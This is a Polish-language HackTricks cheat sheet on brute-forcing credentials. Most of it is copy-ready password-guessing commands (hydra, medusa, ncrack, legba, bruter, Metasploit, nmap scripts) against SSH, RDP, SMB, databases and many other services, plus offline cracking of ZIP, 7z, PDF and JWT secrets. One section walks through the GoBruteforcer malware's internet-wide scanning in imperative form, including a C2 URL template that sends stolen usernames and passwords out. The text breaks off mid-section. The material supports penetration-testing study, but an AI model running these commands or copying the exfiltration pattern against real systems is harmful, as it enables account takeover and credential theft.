# <span class="translation-source-anchor" id="brute-force---cheatsheet"></span>Brute force — ściągawka

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="default-credentials"></span>Domyślne dane logowania

**Wyszukaj w Google** domyślne dane logowania dla używanej technologii lub **skorzystaj z tych linków**:

- [**https://github.com/ihebski/DefaultCreds-cheat-sheet**](https://github.com/ihebski/DefaultCreds-cheat-sheet)
- [**http://www.phenoelit.org/dpl/dpl.html**](http://www.phenoelit.org/dpl/dpl.html)
- [**http://www.vulnerabilityassessment.co.uk/passwordsC.htm**](http://www.vulnerabilityassessment.co.uk/passwordsC.htm)
- [**https://192-168-1-1ip.mobi/default-router-passwords-list/**](https://192-168-1-1ip.mobi/default-router-passwords-list/)
- [**https://datarecovery.com/rd/default-passwords/**](https://datarecovery.com/rd/default-passwords/)
- [**https://bizuns.com/default-passwords-list**](https://bizuns.com/default-passwords-list)
- [**https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv**](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv)
- [**https://github.com/Dormidera/WordList-Compendium**](https://github.com/Dormidera/WordList-Compendium)
- [**https://www.cirt.net/passwords**](https://www.cirt.net/passwords)
- [**http://www.passwordsdatabase.com/**](http://www.passwordsdatabase.com)
- [**https://many-passwords.github.io/**](https://many-passwords.github.io)
- [**https://theinfocentric.com/**](https://theinfocentric.com/)

## <span class="translation-source-anchor" id="create-your-own-dictionaries"></span>**Twórz własne słowniki**

Zbierz jak najwięcej informacji o celu i wygeneruj niestandardowy słownik. Przydatne mogą być następujące narzędzia:

### <span class="translation-source-anchor" id="crunch"></span>Kruszenie

```bash
crunch 4 6 0123456789ABCDEF -o crunch1.txt #From length 4 to 6 using that alphabet
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha # Only length 4 using charset mixalpha (inside file charset.lst)

@ Lower case alpha characters
, Upper case alpha characters
% Numeric characters
^ Special characters including spac
crunch 6 8 -t ,@@^^%%
```

### <span class="translation-source-anchor" id="website-based-wordlists"></span>Listy słów oparte na witrynach internetowych

```bash
# Cewl gets words from the victims page
cewl example.com -m 5 -w words.txt

# Tok (https://github.com/tomnomnom/hacks/tree/master/tok) gets words from a list of URLs
cat /path/to/urls.txt | tok

# https://github.com/m4ll0k/BBTz/blob/master/getjswords.py gets words from a list of JS URLs
cat /path/to/js-urls.txt | python3 getjswords.py
```

### [CUPP](https://github.com/Mebus/cupp)

Generuj hasła na podstawie swojej wiedzy o ofierze (imiona, daty...)

```
python3 cupp.py -h
```

### [Wister](https://github.com/cycurity/wister)

Narzędzie do generowania list słów, które pozwala podać zestaw słów i tworzyć z nich wiele wariantów, tworząc unikalną i odpowiednią listę słów do użycia w przypadku konkretnego celu.

```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst

 __          _______  _____ _______ ______ _____
 \ \        / /_   _|/ ____|__   __|  ____|  __ \
  \ \  /\  / /  | | | (___    | |  | |__  | |__) |
   \ \/  \/ /   | |  \___ \   | |  |  __| |  _  /
    \  /\  /   _| |_ ____) |  | |  | |____| | \ \
     \/  \/   |_____|_____/   |_|  |______|_|  \_\

      Version 1.0.3                    Cycurity

Generating wordlist...
[########################################] 100%
Generated 67885 lines.

Finished in 0.920s.
```

### [pydictor](https://github.com/LandGrey/pydictor)

### <span class="translation-source-anchor" id="wordlists"></span>Listy słów

- [**https://github.com/danielmiessler/SecLists**](https://github.com/danielmiessler/SecLists)
- [**https://github.com/Dormidera/WordList-Compendium**](https://github.com/Dormidera/WordList-Compendium)
- [**https://github.com/kaonashi-passwords/Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi)
- [**https://github.com/google/fuzzing/tree/master/dictionaries**](https://github.com/google/fuzzing/tree/master/dictionaries)
- [**https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm**](https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm)
- [**https://weakpass.com/wordlist/**](https://weakpass.com/wordlist/)
- [**https://wordlists.assetnote.io/**](https://wordlists.assetnote.io/)
- [**https://github.com/fssecur3/fuzzlists**](https://github.com/fssecur3/fuzzlists)
- [**https://hashkiller.io/listmanager**](https://hashkiller.io/listmanager)
- [**https://github.com/Karanxa/Bug-Bounty-Wordlists**](https://github.com/Karanxa/Bug-Bounty-Wordlists)

## <span class="translation-source-anchor" id="internet-wide-bruteforcer-workflow-lessons-from-go-based-scanners"></span>Przepływ pracy narzędzia do brute force'u w całym Internecie (wnioski ze skanerów opartych na Go)

W przepływie skanowania złośliwego oprogramowania GoBruteforcer zaobserwowano następujące zachowania; dokładne wartości zależą od konkretnej próbki.<sup>[[1]](#references)</sup>

- Utrzymuj **pule wątków roboczych dostosowane do architektury** (na przykład 95 współbieżnych wątków na `x86_64/arm64`, 85 na `i686`, 35 na `armv5tel` i domyślnie 50 na pozostałych architekturach), sprawdzaj liczbę aktywnych wątków co sekundę i uruchamiaj nowe, gdy spadnie poniżej docelowej wartości; każdy wątek obsługuje najwyżej jeden docelowy adres IP, po czym kończy działanie.
- Generuj **losowe publiczne adresy IPv4** , ale odrzucaj oczywiście nieroutowalne zakresy oraz zakresy pomijane przez operatora: RFC1918, `100.64.0.0/10`, `127.0.0.0/8`, `0.0.0.0/8`, `169.254.0.0/16`, `198.18.0.0/15`, adresy multicast `>=224.0.0.0/4`, zakresy `/8` z dużym udziałem usług chmurowych (`3/15/16/56`) oraz zakresy `/8` powiązane z Departamentem Obrony USA (`6/7/11/21/22/26/28/29/30/33/55/214/215`).
- **Sprawdź port usługi** przy użyciu krótkiego limitu czasu (~2 s), zanim podejmiesz próbę **logowania jawnym tekstem** (FTP/21, MySQL/3306, Postgres/5432, phpMyAdmin przez HTTP/80); jeśli pobranie danych logowania z C2 się nie powiedzie, użyj **niewielkiej wbudowanej listy danych logowania** .
- **Eksfiltruj trafienia** za pomocą krótkich sygnałów HTTP GET, takich jak `http://<c2>:9090/pst?i=<ip>&c=<svc_code>&u=<user>&p=<pass>&e=<extra>` (kody usług, np. `1=PMA`, `2=MySQL`, `3=FTP`, `4=Postgres`), używając ponownie typowego nagłówka User-Agent przeglądarki, aby wtopić się w ruch.
- **Atak metodą password spray na phpMyAdmin** może sprawdzić około 80 prawdopodobnych ścieżek za pomocą `GET /index.php?lang=en`, wykryć znaczniki PMA (motyw `pmahomme`/`phpmyadmin.css`/`navigation.php`) i odczytać `codemirror.css?v=X.Y.Z`, aby wybrać metodę uwierzytelniania: wersje `<4.9` akceptują parametry GET `pma_username`/`pma_password`; wersje `>=4.9` używają POST z `server=1`, tokenem CSRF `token` i tymi samymi danymi logowania.

## <span class="translation-source-anchor" id="brute-force-from-scan-files"></span>Atak siłowy na podstawie plików ze skanowania

Aby przetestować każdą usługę wykrytą podczas skanowania portów, zamiast uruchamiać osobne narzędzie dla każdej usługi, [BruteSpray](https://github.com/x90skysn3k/brutespray) i [bruter](https://github.com/vflame6/bruter) odczytują dane wyjściowe Nmap (GNMAP/XML), Nessusa, i Nexpose oraz wybierają moduł dla każdej wykrytej usługi.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
nmap -sV -oA scan 10.0.0.0/24 # writes scan.nmap, scan.gnmap and scan.xml

brutespray -f scan.gnmap -u admin -p passwords.txt

# Unauthenticated-access checks and vendor default credentials, then the built-in default wordlists
bruter all -n scan.xml --defaults --vulns
```

## <span class="translation-source-anchor" id="services"></span>Usługi

Posortowano alfabetycznie według nazwy usługi.

### AFP

```bash
nmap -p 548 --script afp-brute <IP>
msf> use auxiliary/scanner/afp/afp_login
msf> set BLANK_PASSWORDS true
msf> set USER_AS_PASS true
msf> set PASS_FILE <PATH_PASSWDS>
msf> set USER_FILE <PATH_USERS>
msf> run
```

### AJP

```bash
nmap --script ajp-brute -p 8009 <IP>
```

### <span class="translation-source-anchor" id="amqp-activemq-rabbitmq-qpid-joram-and-solace"></span>AMQP (ActiveMQ, RabbitMQ, Qpid, JORAM i Solace)

```bash
legba amqp --target localhost:5672 --username admin --password data/passwords.txt [--amql-ssl]
```

### Cassandra

```bash
nmap --script cassandra-brute -p 9160 <IP>
# legba ScyllaDB / Apache Casandra
legba scylla --username cassandra --password wordlists/passwords.txt --target localhost:9042
```

### ClickHouse

[bruter](https://github.com/vflame6/bruter)

```bash
bruter clickhouse -t localhost:9000 -u default -p passwords.txt
```

### <span class="translation-source-anchor" id="cobalt-strike-team-server"></span>Serwer zespołu Cobalt Strike

Operatorzy łączą się z serwerem zespołu przy użyciu jednego wspólnego hasła, więc nie ma nazw użytkowników do odgadnięcia: próbowane są tylko hasła.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
bruter cobaltstrike -t <IP>:50050 -p passwords.txt
```

### CouchDB

```bash
msf> use auxiliary/scanner/couchdb/couchdb_login
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 5984 http-get /
```

### <span class="translation-source-anchor" id="docker-registry"></span>Rejestr Docker

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt  -P /usr/share/brutex/wordlists/password.lst 10.10.10.10 -s 5000 https-get /v2/
```

### Elasticsearch

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 9200 http-get /
```

### etcd

```bash
bruter etcd -t <IP>:2379 -u root -p passwords.txt
```

### FTP

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ftp
ncrack -p 21 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ftp
legba ftp --username admin --password wordlists/passwords.txt --target localhost:21
```

### <span class="translation-source-anchor" id="http-generic-brute"></span>Ogólne łamanie haseł HTTP

#### [**WFuzz**](../pentesting-web/web-tool-wfuzz.md)

### <span class="translation-source-anchor" id="http-basic-auth"></span>Podstawowe uwierzytelnianie HTTP

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst sizzle.htb.local http-get /certsrv/
# Use https-get mode for https
medusa -h <IP> -u <username> -P  <passwords.txt> -M  http -m DIR:/path/to/auth -T 10
legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```

### HTTP - NTLM

```bash
legba http.ntlm1 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
legba http.ntlm2 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```

### <span class="translation-source-anchor" id="http---post-form"></span>HTTP - formularz POST

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst domain.htb  http-post-form "/path/index.php:name=^USER^&password=^PASS^&enter=Sign+in:Login name or password is incorrect" -V
# Use https-post-form mode for https
```

W przypadku http**s** należy zmienić „http-post-form” na „**https-post-form”**

### <span class="translation-source-anchor" id="http---cms----wordpress-joomla-or-drupal-or-moodle"></span>**HTTP - CMS --** (W)ordpress, (J)oomla, (D)rupal lub (M)oodle

```bash
cmsmap -f W/J/D/M -u a -p a https://wordpress.com
# Check also https://github.com/evilsocket/legba/wiki/HTTP
```

### IMAP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> imap -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 993 -f <IP> imap -V
nmap -sV --script imap-brute -p <PORT> <IP>
legba imap --username user --password data/passwords.txt --target localhost:993
```

### InfluxDB

Informacje o dostępie nieuwierzytelnionym i interfejsie API 2.x opartym na tokenach znajdziesz w artykule [Pentesting InfluxDB (8086/TCP)](../network-services-pentesting/8086-pentesting-influxdb.md).

```bash
# InfluxDB 1.x HTTP API (Basic authentication)
bruter influxdb -t <IP>:8086 -u admin -p passwords.txt
```

### IRC

```bash
nmap -sV --script irc-brute,irc-sasl-brute --script-args userdb=/path/users.txt,passdb=/path/pass.txt -p <PORT> <IP>
```

### ISCSI

```bash
nmap -sV --script iscsi-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 3260 <IP>
```

### JWT

```bash
#hashcat
hashcat -m 16500 -a 0 jwt.txt .\wordlists\rockyou.txt

#John
john jwt.txt --wordlist=wordlists.txt --format=HMAC-SHA256

#https://github.com/ticarpi/jwt_tool
python3 jwt_tool.py -d wordlists.txt <JWT token>

#https://github.com/brendan-rius/c-jwt-cracker
./jwtcrack eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc 1234567890 8

#https://github.com/mazen160/jwt-pwn
python3 jwt-cracker.py -jwt eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc -w wordlist.txt

#https://github.com/lmammino/jwt-cracker
jwt-cracker "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.TJVA95OrM7E2cBab30RMHrHDcEfxjoYZgeFONFh7HgQ" "abcdefghijklmnopqrstuwxyz" 6
```

### LDAP

```bash
nmap --script ldap-brute -p 389 <IP>
legba ldap --target 127.0.0.1:389 --username admin --password @wordlists/passwords.txt --ldap-domain example.org --single-match
```

### MQTT

```
ncrack mqtt://127.0.0.1 --user test –P /root/Desktop/pass.txt -v
legba mqtt --target 127.0.0.1:1883 --username admin --password wordlists/passwords.txt
```

### Mongo

```bash
nmap -sV --script mongodb-brute -n -p 27017 <IP>
use auxiliary/scanner/mongodb/mongodb_login
legba mongodb --target localhost:27017 --username root --password data/passwords.txt
```

### MSSQL

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt
```

```bash
legba mssql --username SA --password wordlists/passwords.txt --target localhost:1433
```

### MySQL

```bash
# hydra
hydra -L usernames.txt -P pass.txt <IP> mysql

# msfconsole
msf> use auxiliary/scanner/mysql/mysql_login; set VERBOSE false

# medusa
medusa -h <IP/Host> -u <username> -P <password_list> <-f | to stop medusa on first success attempt> -t <threads> -M mysql

#Legba
legba mysql --username root --password wordlists/passwords.txt --target localhost:3306
```

### Neo4j

Domyślnie Neo4j blokuje konto na 5 sekund po 3 nieudanych próbach logowania. Zablokowane konto odrzuca nawet prawidłowe hasło, więc zgadywanie bez ograniczeń może nie trafić na właściwe.<sup>[[21]](#references)</sup>

```bash
bruter neo4j -t <IP>:7687 -u neo4j -p passwords.txt
```

### OracleSQL

```bash
patator oracle_login sid=<SID> host=<IP> user=FILE0 password=FILE1 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017

./odat.py passwordguesser -s $SERVER -d $SID
./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt

#msf1
msf> use admin/oracle/oracle_login
msf> set RHOSTS <IP>
msf> set RPORT 1521
msf> set SID <SID>

#msf2, this option uses nmap and it fails sometimes for some reason
msf> use scanner/oracle/oracle_login
msf> set RHOSTS <IP>
msf> set RPORTS 1521
msf> set SID <SID>

#for some reason nmap fails sometimes when executing this script
nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid=<SID> <IP>

legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt
```

Aby używać **oracle_login** z **patator** , musisz **zainstalować**:

```bash
pip3 install cx_Oracle --upgrade
```

[Offline’owe łamanie skrótów OracleSQL metodą brute force](https://github.com/carlospolop/hacktricks/blob/master/network-services-pentesting/1521-1522-1529-pentesting-oracle-listener/remote-stealth-pass-brute-force.md#outer-perimeter-remote-stealth-pass-brute-force) (**wersje 11.1.0.6, 11.1.0.7, 11.2.0.1, 11.2.0.2,** i **11.2.0.3**):

```bash
 nmap -p1521 --script oracle-brute-stealth --script-args oracle-brute-stealth.sid=DB11g -n 10.11.21.30
```

### POP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> pop3 -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 995 -f <IP> pop3 -V

# Insecure
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:110

# SSL
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:995 --pop3-ssl
```

### PostgreSQL

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> postgres
medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M postgres
ncrack –v –U /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP>:5432
patator pgsql_login host=<IP> user=FILE0 0=/root/Desktop/user.txt password=FILE1 1=/root/Desktop/pass.txt
use auxiliary/scanner/postgres/postgres_login
nmap -sV --script pgsql-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 5432 <IP>
legba pgsql --username admin --password wordlists/passwords.txt --target localhost:5432
```

### PPTP

Pakiet `.deb` do instalacji można pobrać z [https://http.kali.org/pool/main/t/thc-pptp-bruter/](https://http.kali.org/pool/main/t/thc-pptp-bruter/)

```bash
sudo dpkg -i thc-pptp-bruter*.deb #Install the package
cat rockyou.txt | thc-pptp-bruter –u <Username> <IP>
```

### RDP

```bash
ncrack -vv --user <User> -P pwds.txt rdp://<IP>
hydra -V -f -L <userslist> -P <passwlist> rdp://<IP>
legba rdp --target localhost:3389 --username admin --password data/passwords.txt [--rdp-domain <RDP_DOMAIN>] [--rdp-ntlm] [--rdp-admin-mode] [--rdp-auto-logon]
```

### Redis

```bash
msf> use auxiliary/scanner/redis/redis_login
nmap --script redis-brute -p 6379 <IP>
hydra –P /path/pass.txt redis://<IP>:<PORT> # 6379 is the default
legba redis --target localhost:6379 --username admin --password data/passwords.txt [--redis-ssl]
```

### Rexec

Informacje o działaniu usługi Rexec uwierzytelnianej hasłem znajdziesz w [Testowanie penetracyjne Rexec (512/TCP)](../network-services-pentesting/512-pentesting-rexec.md).

```bash
hydra -l <username> -P <password_file> rexec://<Victim-IP> -v -V
```

### Rlogin

Informacje o uwierzytelnianiu zaufanym hostem i dostępie do terminala znajdziesz w [Testowanie penetracyjne Rlogin (513/TCP)](../network-services-pentesting/pentesting-rlogin.md#rlogin-513tcp).

```bash
hydra -l <username> -P <password_file> rlogin://<Victim-IP> -v -V
```

### Rsh

Informacje o uwierzytelnianiu zaufanym hostem i zdalnym wykonywaniu poleceń znajdziesz w [Testowanie penetracyjne Rsh (514/TCP)](../network-services-pentesting/pentesting-rlogin.md#rsh-514tcp).

```bash
hydra -L <Username_list> rsh://<Victim_IP> -v -V
```

[http://pentestmonkey.net/tools/misc/rsh-grind](http://pentestmonkey.net/tools/misc/rsh-grind)

### Rsync

```bash
nmap -sV --script rsync-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 873 <IP>
```

### RTSP

```bash
hydra -l root -P passwords.txt <IP> rtsp
```

### SFTP

```bash
legba sftp --username admin --password wordlists/passwords.txt --target localhost:22
# Try keys from a folder
legba sftp --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

### SNMP

```bash
msf> use auxiliary/scanner/snmp/snmp_login
nmap -sU --script snmp-brute <target> [--script-args snmp-brute.communitiesdb=<wordlist> ]
onesixtyone -c /usr/share/metasploit-framework/data/wordlists/snmp_default_pass.txt <IP>
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt target.com snmp
```

### SMB

```bash
nmap --script smb-brute -p 445 <IP>
hydra -l Administrator -P words.txt 192.168.1.12 smb -t 1
legba smb --target share.company.com --username admin --password data/passwords.txt [--smb-workgroup <SMB_WORKGROUP>] [--smb-share <SMB_SHARE>]
```

### SMPP

```bash
bruter smpp -t localhost:2775 -u smppclient1 -p passwords.txt
```

### SMTP

```bash
hydra -l <username> -P /path/to/passwords.txt <IP> smtp -V
hydra -l <username> -P /path/to/passwords.txt -s 587 <IP> -S -v -V #Port 587 for SMTP with SSL
legba smtp --username admin@example.com --password wordlists/passwords.txt --target localhost:25 [--smtp-mechanism <mech>]
```

### SOCKS

```bash
nmap  -vvv -sCV --script socks-brute --script-args userdb=users.txt,passdb=/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt,unpwndb.timelimit=30m -p 1080 <IP>
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt
# With alternative address
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt --socks5-address 'internal.company.com' --socks5-port 8080
```

### SQL Server

```bash
#Use the NetBIOS name of the machine as domain
crackmapexec mssql <IP> -d <Domain Name> -u usernames.txt -p passwords.txt
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> mssql
medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M mssql
nmap -p 1433 --script ms-sql-brute --script-args mssql.domain=DOMAIN,userdb=customuser.txt,passdb=custompass.txt,ms-sql-brute.brute-windows-accounts <host> #Use domain if needed. Be careful with the number of passwords in the list, this could block accounts
msf> use auxiliary/scanner/mssql/mssql_login #Be careful, you can block accounts. If you have a domain set it and use USE_WINDOWS_ATHENT
```

### SSH

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ssh
ncrack -p 22 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ssh
patator ssh_login host=<ip> port=22 user=root 0=/path/passwords.txt password=FILE0 -x ignore:mesg='Authentication failed'
legba ssh --username admin --password wordlists/passwords.txt --target localhost:22
# Try keys from a folder
legba ssh --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

#### <span class="translation-source-anchor" id="weak-ssh-keys--debian-predictable-prng"></span>Słabe klucze SSH / przewidywalny generator liczb pseudolosowych w Debianie

Niektóre systemy mają znane wady w ziarnie losowym używanym do generowania materiału kryptograficznego. Może to prowadzić do drastycznego zmniejszenia przestrzeni kluczy, co umożliwia atak siłowy za pomocą narzędzi takich jak [snowdroppe/ssh-keybrute](https://github.com/snowdroppe/ssh-keybrute). Dostępne są również wcześniej wygenerowane zestawy słabych kluczy, takie jak [g0tmi1k/debian-ssh](https://github.com/g0tmi1k/debian-ssh).

### <span class="translation-source-anchor" id="stomp-activemq-rabbitmq-hornetq-and-openmq"></span>STOMP (ActiveMQ, RabbitMQ, HornetQ i OpenMQ)

Tekstowy protokół STOMP to powszechnie używany protokół komunikacyjny, który **umożliwia płynną komunikację i interakcję z popularnymi usługami kolejkowania wiadomości** , takimi jak RabbitMQ, ActiveMQ, HornetQ i OpenMQ. Zapewnia ustandaryzowany i wydajny sposób wymiany wiadomości oraz wykonywania różnych operacji związanych z przesyłaniem wiadomości.

```bash
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
```

### Telnet

```bash
hydra -l root -P passwords.txt [-t 32] <IP> telnet
ncrack -p 23 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M telnet

legba telnet \
    --username admin \
    --password wordlists/passwords.txt \
    --target localhost:23 \
    --telnet-user-prompt "login: " \
    --telnet-pass-prompt "Password: " \
    --telnet-prompt ":~$ " \
    --single-match # this option will stop the program when the first valid pair of credentials will be found, can be used with any plugin
```

### Vault (HashiCorp)

Blokada kont użytkowników Vault jest domyślnie włączona dla metod uwierzytelniania `userpass`, `ldap` i `approle`: 5 nieudanych prób logowania blokuje konto użytkownika na 15 minut, a zablokowany użytkownik nie może się zalogować, dopóki blokada nie wygaśnie.<sup>[[22]](#references)</sup>

```bash
# userpass auth method at its default mount
bruter vault -t <IP>:8200 -u users.txt -p passwords.txt
```

### VNC

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt -s <PORT> <IP> vnc
medusa -h <IP> –u root -P /root/Desktop/pass.txt –M vnc
ncrack -V --user root -P /root/Desktop/pass.txt <IP>:>POR>T
patator vnc_login host=<IP> password=FILE0 0=/root/Desktop/pass.txt –t 1 –x retry:fgep!='Authentication failure' --max-retries 0 –x quit:code=0
use auxiliary/scanner/vnc/vnc_login
nmap -p 5900,5901 --script vnc-brute --script-args brute.credfile=wordlist.txt <IP>
legba vnc --target localhost:5901 --password data/passwords.txt

#Metasploit
use auxiliary/scanner/vnc/vnc_login
set RHOSTS <ip>
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/passwords.lst
```

### Winrm

```bash
crackmapexec winrm <IP> -d <Domain Name> -u usernames.txt -p passwords.txt
```


## <span class="translation-source-anchor" id="local"></span>Lokalne

### <span class="translation-source-anchor" id="online-cracking-databases"></span>Internetowe bazy danych do łamania haseł

- [~~http://hashtoolkit.com/reverse-hash?~~](http://hashtoolkit.com/reverse-hash?) (MD5 i SHA1)
- [https://shuck.sh/get-shucking.php](https://shuck.sh/get-shucking.php) (MSCHAPv2/PPTP-VPN/NetNTLMv1 z ESS/SSP lub bez nich i z dowolną wartością challenge)
- [https://www.onlinehashcrack.com/](https://www.onlinehashcrack.com) (skróty, przechwycone pakiety WPA2 oraz archiwa MS Office, ZIP, PDF...)
- [https://crackstation.net/](https://crackstation.net) (skróty)
- [https://md5decrypt.net/](https://md5decrypt.net) (MD5)
- [https://gpuhash.me/](https://gpuhash.me) (skróty i skróty plików)
- [https://hashes.org/search.php](https://hashes.org/search.php) (skróty)
- [https://www.cmd5.org/](https://www.cmd5.org) (skróty)
- [https://hashkiller.co.uk/Cracker](https://hashkiller.co.uk/Cracker) (MD5, NTLM, SHA1, MySQL5, SHA256, SHA512)
- [https://www.md5online.org/md5-decrypt.html](https://www.md5online.org/md5-decrypt.html) (MD5)
- [http://reverse-hash-lookup.online-domain-tools.com/](http://reverse-hash-lookup.online-domain-tools.com)

Sprawdź to, zanim spróbujesz złamać hash metodą brute force.

### ZIP

```bash
#sudo apt-get install fcrackzip
fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' chall.zip
```

```bash
zip2john file.zip > zip.john
john zip.john
```

```bash
#$zip2$*0*3*0*a56cb83812be3981ce2a83c581e4bc4f*4d7b*24*9af41ff662c29dfff13229eefad9a9043df07f2550b9ad7dfc7601f1a9e789b5ca402468*694b6ebb6067308bedcd*$/zip2$
hashcat.exe -m 13600 -a 0 .\hashzip.txt .\wordlists\rockyou.txt
.\hashcat.exe -m 13600 -i -a 0 .\hashzip.txt #Incremental attack
```

#### <span class="translation-source-anchor" id="known-plaintext-zip-attack"></span>Atak na plik ZIP z użyciem znanego tekstu jawnego

Użyj [`bkcrack`](https://github.com/kimci86/bkcrack) w przypadku wpisów **ZipCrypto** , gdy znasz co najmniej 12 bajtów strumienia sprzed szyfrowania, w tym 8 kolejnych bajtów. Wpis zapisany bez kompresji udostępnia oryginalne bajty pliku jako ten strumień. W przypadku wpisu DEFLATE sama znajomość oryginalnego pliku nie wystarczy: atak wymaga zgodnych bajtów skompresowanych danych, które zależą od kompresora i jego ustawień. `bkcrack` odzyskuje klucze wewnętrzne; odzyskanie oryginalnego hasła jest opcjonalne.<sup>[[16]](#references)[[17]](#references)</sup> Zobacz [porady dotyczące ZIP](../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/zips-tricks.md), aby przeprowadzić analizę strukturalną plików ZIP.

```bash
bkcrack -L encrypted.zip  # identify ZipCrypto and Store/Deflate entries
# Stored member: known.txt contains the member's original bytes (or a known prefix).
bkcrack -C encrypted.zip -c entry.txt -p known.txt
# Deflated member: matching.zip must contain the same compressed stream.
bkcrack -C encrypted.zip -c entry.txt -P matching.zip -p entry.txt
# Replace KEY0..KEY2 with the three recovered keys; assumes entries share a password.
bkcrack -C encrypted.zip -k KEY0 KEY1 KEY2 -D decrypted.zip
```

### 7z

```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
```

```bash
#Download and install requirements for 7z2john
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```

### PDF

```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
#pdf2john didn't work well, john didn't know which hash type was
# To permanently decrypt the pdf
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

### <span class="translation-source-anchor" id="pdf-owner-password"></span>Hasło właściciela PDF

Aby złamać hasło właściciela PDF, sprawdź to: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
